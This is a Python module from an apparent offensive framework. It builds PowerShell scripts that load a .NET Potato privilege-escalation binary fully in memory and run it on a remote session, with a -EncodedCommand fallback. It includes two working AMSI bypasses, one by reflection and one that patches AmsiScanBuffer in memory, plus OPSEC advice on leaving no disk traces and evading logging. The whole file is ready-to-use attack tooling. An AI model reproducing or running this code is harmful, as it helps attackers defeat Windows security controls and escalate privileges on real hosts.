"""
winxploit.modules.escalation.potato.reflective_loader - In-Memory .NET Loader
===============================================================================

Provides :class:`ReflectiveLoader`, responsible for generating and executing
PowerShell scripts that load .NET assemblies entirely in memory using
``[Reflection.Assembly]::Load()``.  This avoids touching disk with the
exploit binary, significantly reducing the forensic footprint compared to
the traditional drop-to-disk execution approach.

The loader works with any .NET Framework or .NET Core assembly (all Potato
variant tools are .NET applications) and optionally prepends an AMSI bypass
to prevent the PowerShell host from flagging the in-memory assembly load.

Workflow:
    1. Read the local .NET binary and base64-encode it.
    2. Generate a PowerShell script that decodes the base64 payload,
       loads the resulting bytes as a .NET assembly, and invokes the
       assembly's entry point with operator-supplied arguments.
    3. Deliver the script to the target via ``session.execute_ps()``
       (or fall back to ``session.execute()`` with a ``powershell -enc``
       wrapper).

OPSEC notes:
    - No file is written to disk on the target.
    - Script Block Logging (EventID 4104) will record the PowerShell
      commands; consider pairing with an evasion module.
    - AMSI may flag the base64 payload if it contains known signatures.
      Use the ``amsi_bypass`` option to prepend a bypass.

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import base64
import logging
import textwrap
from pathlib import Path
from typing import Any

logger = logging.getLogger(__name__)

# ---------------------------------------------------------------------------
# AMSI bypass snippets
# ---------------------------------------------------------------------------

# Simple AMSI bypass using reflection to set amsiInitFailed.
# This is a well-known technique and may be flagged by updated signatures.
# Operators should consider using custom bypasses for live engagements.
_AMSI_BYPASS_REFLECTION: str = textwrap.dedent(r"""
    $a=[Ref].Assembly.GetTypes()
    ForEach($t in $a){
        if($t.Name -like "*siUt*"){
            $f=$t.GetFields('NonPublic,Static')
            ForEach($fi in $f){
                if($fi.Name -like "*Context"){
                    $fi.SetValue($null,[IntPtr]::Zero)
                }
            }
        }
    }
""").strip()

# Alternative: patch AmsiScanBuffer in memory.
_AMSI_BYPASS_PATCH: str = textwrap.dedent(r"""
    $w=Add-Type -MemberDefinition '[DllImport("kernel32")]public static extern IntPtr GetProcAddress(IntPtr h,string p);[DllImport("kernel32")]public static extern IntPtr LoadLibrary(string l);[DllImport("kernel32")]public static extern bool VirtualProtect(IntPtr a,UIntPtr s,uint n,out uint o);' -Name 'W' -Namespace 'K32' -PassThru
    $a=$w::LoadLibrary("amsi.dll")
    $p=$w::GetProcAddress($a,"AmsiScanBuffer")
    $old=0
    $w::VirtualProtect($p,[UIntPtr]5,0x40,[ref]$old)|Out-Null
    $patch=[Byte[]](0xB8,0x57,0x00,0x07,0x80,0xC3)
    [System.Runtime.InteropServices.Marshal]::Copy($patch,0,$p,6)
    $w::VirtualProtect($p,[UIntPtr]5,$old,[ref]$old)|Out-Null
""").strip()

_AMSI_BYPASSES: dict[str, str] = {
    "reflection": _AMSI_BYPASS_REFLECTION,
    "patch": _AMSI_BYPASS_PATCH,
}


# ---------------------------------------------------------------------------
# ReflectiveLoader
# ---------------------------------------------------------------------------


class ReflectiveLoader:
    """In-memory .NET assembly loader for Potato variant binaries.

    Generates PowerShell scripts that use ``[Reflection.Assembly]::Load()``
    to load .NET assemblies directly from memory, eliminating the need to
    write the binary to disk on the target system.

    Usage::

        loader = ReflectiveLoader()
        script = loader.generate_loader_script(
            binary_path="/path/to/GodPotato-NET4.exe",
            arguments='-cmd "whoami"',
        )
        # script is a PowerShell string ready for execution

        # Or execute directly on a session:
        result = await loader.execute_reflective(
            session=session,
            binary_path="/path/to/GodPotato-NET4.exe",
            arguments='-cmd "whoami"',
        )
    """

    def __init__(
        self,
        *,
        amsi_bypass: str | None = None,
        max_binary_size: int = 50 * 1024 * 1024,
    ) -> None:
        """Initialise the reflective loader.

        Args:
            amsi_bypass: AMSI bypass technique to use.  Valid values are
                ``"reflection"`` (set amsiInitFailed via reflection),
                ``"patch"`` (patch AmsiScanBuffer in memory), or ``None``
                (no bypass).  Can also be a raw PowerShell string for a
                custom bypass.
            max_binary_size: Maximum binary size in bytes.  Binaries
                larger than this are rejected to prevent excessive memory
                usage during base64 encoding.  Default: 50 MB.
        """
        self._amsi_bypass = amsi_bypass
        self._max_binary_size = max_binary_size

    # ------------------------------------------------------------------
    # Public API
    # ------------------------------------------------------------------

    def generate_loader_script(
        self,
        binary_path: str | Path,
        arguments: str = "",
        *,
        amsi_bypass: str | None = ...,  # type: ignore[assignment]
    ) -> str:
        """Generate a PowerShell script for in-memory .NET assembly execution.

        The generated script:
        1. (Optionally) executes an AMSI bypass.
        2. Decodes the base64-encoded binary to a byte array.
        3. Calls ``[Reflection.Assembly]::Load($bytes)`` to load the
           assembly in the current AppDomain.
        4. Invokes the assembly's entry point with the provided arguments.

        Args:
            binary_path: Local filesystem path to the .NET assembly
                (e.g. ``GodPotato-NET4.exe``).
            arguments: Command-line arguments to pass to the assembly's
                entry point.
            amsi_bypass: Override the instance-level AMSI bypass setting
                for this specific invocation.  Pass ``None`` to disable,
                or a bypass name / raw PowerShell string.

        Returns:
            A complete PowerShell script string ready for execution.

        Raises:
            FileNotFoundError: If the binary file does not exist.
            ValueError: If the binary exceeds the maximum allowed size.
        """
        path = Path(binary_path)
        if not path.is_file():
            raise FileNotFoundError(
                f"Binary not found: {path}"
            )

        file_size = path.stat().st_size
        if file_size > self._max_binary_size:
            raise ValueError(
                f"Binary {path.name} is {file_size:,} bytes, exceeding "
                f"the maximum of {self._max_binary_size:,} bytes"
            )

        # Read and base64-encode the binary
        raw_bytes = path.read_bytes()
        b64_payload = base64.b64encode(raw_bytes).decode("ascii")

        logger.info(
            "Generated reflective loader for %s (%d bytes, %d base64 chars)",
            path.name,
            file_size,
            len(b64_payload),
        )

        # Determine AMSI bypass
        bypass_code = self._resolve_amsi_bypass(
            amsi_bypass if amsi_bypass is not ... else self._amsi_bypass
        )

        # Build the arguments array for the entry point
        args_array = self._build_args_array(arguments)

        # Construct the PowerShell script
        script_parts: list[str] = []

        # Error action preference
        script_parts.append("$ErrorActionPreference = 'Stop'")
        script_parts.append("")

        # AMSI bypass (if requested)
        if bypass_code:
            script_parts.append("# --- AMSI Bypass ---")
            script_parts.append("try {")
            script_parts.append(f"    {bypass_code}")
            script_parts.append("} catch {")
            script_parts.append(
                '    Write-Host "[!] AMSI bypass failed: $_"'
            )
            script_parts.append("}")
            script_parts.append("")

        # Base64 decode and assembly load
        script_parts.append("# --- Reflective Assembly Load ---")
        script_parts.append(f"$b64 = '{b64_payload}'")
        script_parts.append(
            "$bytes = [System.Convert]::FromBase64String($b64)"
        )
        script_parts.append(
            "$assembly = [Reflection.Assembly]::Load($bytes)"
        )
        script_parts.append("")

        # Entry point invocation
        script_parts.append("# --- Entry Point Invocation ---")
        script_parts.append(
            "$entryPoint = $assembly.EntryPoint"
        )
        script_parts.append("if ($entryPoint -eq $null) {")
        script_parts.append(
            '    Write-Error "Assembly has no entry point"'
        )
        script_parts.append("    exit 1")
        script_parts.append("}")
        script_parts.append("")

        # Build args and invoke
        script_parts.append(f"$argArray = {args_array}")
        script_parts.append("")

        # Determine if the entry point takes parameters
        script_parts.append(
            "$params = $entryPoint.GetParameters()"
        )
        script_parts.append("if ($params.Count -gt 0) {")
        script_parts.append(
            "    $entryPoint.Invoke($null, @(,$argArray))"
        )
        script_parts.append("} else {")
        script_parts.append(
            "    $entryPoint.Invoke($null, $null)"
        )
        script_parts.append("}")

        return "\n".join(script_parts)

    async def execute_reflective(
        self,
        session: Any,
        binary_path: str | Path,
        arguments: str = "",
        *,
        amsi_bypass: str | None = ...,  # type: ignore[assignment]
        timeout: int = 120,
    ) -> dict[str, Any]:
        """Generate and execute the reflective loader on a remote session.

        This is the primary high-level method.  It generates the loader
        script and delivers it to the target via the session's PowerShell
        execution capability.

        Args:
            session: Active session to the target host.  Must support
                either ``execute_ps()`` (preferred) or ``execute()``
                for PowerShell delivery.
            binary_path: Local path to the .NET assembly.
            arguments: Arguments for the assembly entry point.
            amsi_bypass: Override the instance-level AMSI bypass.
            timeout: Execution timeout in seconds.

        Returns:
            A dict with keys: ``success`` (bool), ``stdout`` (str),
            ``stderr`` (str), ``return_code`` (int), ``method`` (str).
        """
        script = self.generate_loader_script(
            binary_path=binary_path,
            arguments=arguments,
            amsi_bypass=amsi_bypass if amsi_bypass is not ... else self._amsi_bypass,
        )

        logger.info(
            "Executing reflective loader on session (script length: %d chars)",
            len(script),
        )

        # Prefer execute_ps() if available (native PowerShell execution)
        if hasattr(session, "execute_ps"):
            result = await session.execute_ps(script)
            method = "execute_ps"
        else:
            # Fall back to powershell -EncodedCommand
            encoded_cmd = self._encode_powershell_command(script)
            cmd = f"powershell.exe -NoProfile -NonInteractive -EncodedCommand {encoded_cmd}"
            result = await session.execute(cmd)
            method = "encoded_command"

        # Normalise result
        stdout = ""
        stderr = ""
        return_code = 0

        if hasattr(result, "stdout"):
            stdout = result.stdout or ""
            stderr = getattr(result, "stderr", "") or ""
            return_code = getattr(result, "return_code", 0)
        elif isinstance(result, str):
            stdout = result
        else:
            stdout = str(result) if result else ""

        success = return_code == 0 and "error" not in stderr.lower()

        logger.info(
            "Reflective execution completed (method=%s, rc=%d, success=%s)",
            method,
            return_code,
            success,
        )

        return {
            "success": success,
            "stdout": stdout,
            "stderr": stderr,
            "return_code": return_code,
            "method": method,
        }

    # ------------------------------------------------------------------
    # Private helpers
    # ------------------------------------------------------------------

    def _resolve_amsi_bypass(self, bypass: str | None) -> str:
        """Resolve an AMSI bypass name to its PowerShell code.

        Args:
            bypass: Bypass name (``"reflection"``, ``"patch"``), a raw
                PowerShell string, or ``None`` for no bypass.

        Returns:
            PowerShell code string, or empty string if no bypass.
        """
        if bypass is None:
            return ""
        if bypass in _AMSI_BYPASSES:
            return _AMSI_BYPASSES[bypass]
        # Treat as raw PowerShell code
        return bypass

    @staticmethod
    def _build_args_array(arguments: str) -> str:
        """Convert a command-line argument string to a PowerShell array literal.

        Handles basic quoting for arguments containing spaces.

        Args:
            arguments: Space-separated argument string.

        Returns:
            A PowerShell array literal (e.g. ``@('-cmd','whoami')``).
        """
        if not arguments.strip():
            return "@()"

        # Simple argument parser that respects double-quoted strings
        args: list[str] = []
        current = ""
        in_quotes = False

        for char in arguments:
            if char == '"' and not in_quotes:
                in_quotes = True
            elif char == '"' and in_quotes:
                in_quotes = False
            elif char == ' ' and not in_quotes:
                if current:
                    args.append(current)
                    current = ""
            else:
                current += char

        if current:
            args.append(current)

        if not args:
            return "@()"

        escaped = []
        for arg in args:
            # Escape single quotes within PowerShell string literals
            safe = arg.replace("'", "''")
            escaped.append(f"'{safe}'")

        return "@(" + ",".join(escaped) + ")"

    @staticmethod
    def _encode_powershell_command(script: str) -> str:
        """Encode a PowerShell script for use with ``-EncodedCommand``.

        The script is encoded as UTF-16LE then base64-encoded, which is
        the format expected by ``powershell.exe -EncodedCommand``.

        Args:
            script: PowerShell script source code.

        Returns:
            Base64-encoded UTF-16LE string suitable for ``-EncodedCommand``.
        """
        encoded_bytes = script.encode("utf-16-le")
        return base64.b64encode(encoded_bytes).decode("ascii")
